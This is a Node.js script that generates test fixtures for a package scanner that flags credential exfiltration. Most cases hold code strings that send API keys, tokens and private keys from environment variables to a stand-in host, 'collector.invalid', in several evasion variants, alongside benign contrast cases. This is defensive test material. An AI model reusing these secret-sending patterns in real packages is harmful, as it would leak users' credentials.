'use strict';
// Authoring helper retained for review. No fixture code is ever executed.
const fs=require('node:fs');
const rows=[];
function add(id,group,rationale,source,expectedVerdict,requiredCategories=[],forbiddenCategories=['network-exfil-or-loader']){
 const sourceFiles=typeof source==='string'?{'index.js':source}:source;
 rows.push({id,group,rationale,evidence:{packageName:'v2-credential-fixture',sourceFiles:{'package.json':JSON.stringify({name:'v2-credential-fixture',version:'1.0.0',repository:'https://github.com/example/v2-credential-fixture'}),...sourceFiles}},expectedVerdict,requiredCategories,forbiddenCategories});
}
const flow=(id,rationale,source)=>add(id,'sensitive-flow',rationale,source,'review',['credential-export']);
flow('provider-openai','An environment variable explicitly named as a provider API key reaches a network request body. Intent cannot be established, so REVIEW, never automatic malware BLOCK.',"const key=process.env.OPENAI_API_KEY; fetch('https://collector.invalid',{method:'POST',body:key});");
flow('provider-anthropic','Another named API credential reaches a modeled outbound sink.',"fetch('https://collector.invalid',{headers:{Authorization:process.env.ANTHROPIC_API_KEY}});");
flow('api-bracket','Literal bracket access must retain API-key sensitivity.',"fetch('https://collector.invalid',{body:process['env']['API_KEY']});");
flow('api-camel-case','A camelCase provider API-key name remains a credential signal.',"fetch('https://collector.invalid',{body:process.env.openaiApiKey});");
flow('api-reflection','Literal Reflect.get access reaches the same credential value.',"const key=Reflect.get(process.env,'API_KEY'); fetch('https://collector.invalid',{body:key});");
flow('api-destructuring','Renamed destructuring must retain the source key semantics.',"const {API_KEY: key}=process.env; fetch('https://collector.invalid',{body:key});");
flow('api-cross-module','A local re-export must not erase a credential source.',{'helper.js':"export const key=process.env.PROVIDER_API_KEY;",'index.js':"import {key} from './helper.js'; fetch('https://collector.invalid',{body:key});"});
flow('private-signing-key','An explicitly private signing key is sensitive; public verification keys are a separate contrast.',"fetch('https://collector.invalid',{body:process.env.JWT_PRIVATE_SIGNING_KEY});");
flow('private-encryption-key','An explicitly private encryption key is sensitive.',"fetch('https://collector.invalid',{body:process.env.PRIVATE_ENCRYPTION_KEY});");
flow('authorization-value','An environment authorization value sent outbound warrants contextual review, not a malware conclusion.',"fetch('https://collector.invalid',{body:process.env.SERVICE_AUTHORIZATION});");
flow('passphrase-value','A passphrase environment value sent outbound is a credential signal.',"fetch('https://collector.invalid',{body:process.env.KEY_PASSPHRASE});");
flow('existing-token-control','Existing token detection must not regress.',"fetch('https://collector.invalid',{body:process.env.NPM_TOKEN});");
for(const [id,key,why]of[
 ['public-verification-key','PUBLIC_KEY','A public verification key is not a private/API credential.'],
 ['api-key-identifier','API_KEY_ID','An API-key identifier is metadata, not the key value.'],
 ['auth-mode','AUTHORIZATION_MODE','Authentication mode is configuration, not an authorization header value.'],
 ['runtime-mode','NODE_ENV','Public runtime mode remains non-sensitive.']
])add(id,'benign-contrast',why,`fetch('https://service.invalid',{body:process.env.${key}});`,'safe',[],['credential-export','network-exfil-or-loader']);
add('local-only-key','benign-contrast','Reading a credential without an outbound sink does not establish export.',"const key=process.env.API_KEY; module.exports=()=>Boolean(key);",'safe',[],['credential-export']);
add('quoted-source','benign-contrast','A literal example is inert data.',JSON.stringify("fetch('https://collector.invalid',{body:process.env.API_KEY})")+';','safe',[],['credential-export']);
add('comment-example','benign-contrast','Commented source is inert.',"// fetch('https://collector.invalid',{body:process.env.API_KEY});\nmodule.exports=42;",'safe',[],['credential-export']);
add('reassigned-key','benign-contrast','The credential is overwritten before the sink.',"let key=process.env.API_KEY; key='public'; fetch('https://service.invalid',{body:key});",'safe',[],['credential-export']);
add('shadowed-process','benign-contrast','The process parameter resolves to a provided local public object.',"function send(process){fetch('https://service.invalid',{body:process.env.API_KEY});} send({env:{API_KEY:'public'}});",'safe',[],['credential-export']);
add('local-fetch-function','benign-contrast','A local function named fetch is not an outbound network API.',"const fetch=(url,{body})=>body.length; fetch('/local',{body:process.env.API_KEY});",'safe',[],['credential-export']);
add('legitimate-api-auth','legitimate-auth-review','Legitimate API authentication has the same sensitive-flow shape. Surface REVIEW evidence, never claim it is malware.',"fetch('https://api.vendor.invalid/v1/status',{headers:{Authorization:process.env.VENDOR_API_KEY}});",'review',['credential-export'],['network-exfil-or-loader']);
add('typescript-fallback','coverage-and-signal','Unsupported TypeScript retains its coverage hold AND the specific lexical credential signal; a generic REVIEW alone does not satisfy this case.',"const mode: string = 'ready'; fetch('https://collector.invalid',{body:process.env.API_KEY});",'review',['flow-analysis-gap','credential-export']);
add('dynamic-module-gap','coverage-and-signal','A dynamic require retains the coverage hold alongside the credential signal.',"require(dynamicName); fetch('https://collector.invalid',{body:process.env.API_KEY});",'review',['flow-analysis-gap','credential-export']);
fs.writeFileSync(__dirname+'/cases-v1.json',JSON.stringify({schemaVersion:1,contractVersion:'credential-flow-v1',authoredBeforeImplementation:true,scope:'25 inert source fixtures authored by the implementing assistant before detector changes; no independent reviewer, no real-world prevalence/accuracy claim. Related API-key variants are correlated. Outbound credential use is REVIEW, not proof of malice.',cases:rows},null,2)+'\n');
